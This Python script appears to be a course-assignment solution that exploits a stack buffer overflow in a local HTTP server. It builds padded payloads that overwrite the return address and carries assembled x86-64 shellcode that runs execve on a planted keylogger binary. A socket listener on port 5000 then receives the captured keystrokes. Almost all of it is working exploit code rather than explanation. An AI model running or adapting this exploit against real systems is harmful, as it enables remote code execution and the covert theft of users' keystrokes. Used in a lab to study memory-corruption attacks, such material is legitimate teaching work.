import socket

from keystone import *
from pwn import *
import sys

### CONFIGS ###
server_addr = "localhost"
port = 8080
original_rbp = 0x7ffff6f42dd0 # 0x7ffff7608a00 # The rbp value for a normal execution of log_header when N = 1 (get this with GDB)
input_buffer_rbp_offset = 0x250 # The input buffer starts at original_rbp-0x250 (see disassembly)
input_buffer_prefix_len = 49 # The server already adds 49 bytes at the start of the input buffer ("== Request from"...)
message_prefix = b"GET /data.txt HTTP/1.1\r\n" # Start of the valid HTTP request
message_prefix_len = len(message_prefix)


# Wait to copy the keylogger binary to the remote machine (allowed in scenario 1)
# For example, with scp (see assignment)
input("Copy the 'keylogger' binary to 'server_data'. Input anything to continue...")


### CREATE THE CRASH PAYLOAD ###
crash_payload = message_prefix
padding_size = input_buffer_rbp_offset + 8 - input_buffer_prefix_len - len(crash_payload) # Extra 8 bytes to account for the caller's rbp
crash_payload += b"q" * padding_size # Add padding to reach the location of the return address
crash_payload += 0xffffffffffffffff.to_bytes(8, "little") # Add the new return address (little endian)
crash_payload += b"\r\n\r\n"


### CREATE THE ATTACK PAYLOAD ###
keylogger = b"./keylogger"
placeholder = b"12345678"
keylogger_len = len(keylogger)
placeholder_len = len(placeholder)
# The offset of our injected payload wrt the 'rsp' after entering the shell code
payload_to_rsp_offset = 0x10 + input_buffer_rbp_offset - input_buffer_prefix_len - message_prefix_len
shell_code=f"""
  # Setup execve args
  # Note: when launching a program from a shell, the first command line argument in argv is the command invocation that launched the program.
  # If you do not follow this convention (like in this example), make sure your keylogger starts processing the program arguments starting at index 0 instead of 1!
  lea rdi, [rsp-{payload_to_rsp_offset}] # Ptr to injected "./keylogger" string
  lea rsi, [rsp-{payload_to_rsp_offset - keylogger_len}] # Argv: ptr to placeholder (future NULL ptr to denote an empty array)
  lea rdx, [rsp-{payload_to_rsp_offset - keylogger_len}] # Envp: we can use the same array as for argv as they are both empty
  # Put a NULL ptr in the placeholder at run time
  xor rax, rax
  mov [rdx], rax
  # Perform the execve syscall
  mov al, 59
  syscall
"""

# Assemble the shell code
ks = Ks(KS_ARCH_X86, KS_MODE_64)
encoding, _ = ks.asm(shell_code)

# Build the payload
sc1_exploit = message_prefix
sc1_exploit += keylogger + placeholder # Add the argument values
sc1_exploit += bytes(encoding) # Add assembled shell code
padding_size = input_buffer_rbp_offset + 8 - input_buffer_prefix_len - len(sc1_exploit)
sc1_exploit += b"q" * padding_size
new_retaddr = original_rbp - input_buffer_rbp_offset + input_buffer_prefix_len + message_prefix_len + keylogger_len + placeholder_len # The new (absolute) return address points to the first byte of the shell code
sc1_exploit += new_retaddr.to_bytes((new_retaddr.bit_length() + 7) // 8, byteorder = "little") # Add the new little endian return address without trailing null bytes
sc1_exploit += b"\r\n\r\n"

# Check for \0 bytes bcs we cannot inject those in this scenario
if 0 in sc1_exploit:
  print("The payload contains null bytes. Rewrite it to eliminate them!")
  sys.exit(0)


### PERFORM THE ATTACK ###
r = remote(server_addr, port)
#r.send(crash_payload) # Send crash payload
# r.interactive()        # lets you see any last output before hang
# sys.exit()
# You can read the response using `r.recv()` or `r.recvall()`
#print(r.recvall())
sleep(2) # Let the server restart
remote(server_addr, port).send(sc1_exploit) # Send attack payload

HOST = "0.0.0.0"
PORT = 5000

with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
    s.bind((HOST, PORT))
    s.listen(1)
    print(f"Listening on {HOST}:{PORT}...")

    conn, addr = s.accept()
    with conn:
        print(f"Connected by {addr}")
        while True:
            data = conn.recv(1024)
            print(data.decode(), end='')
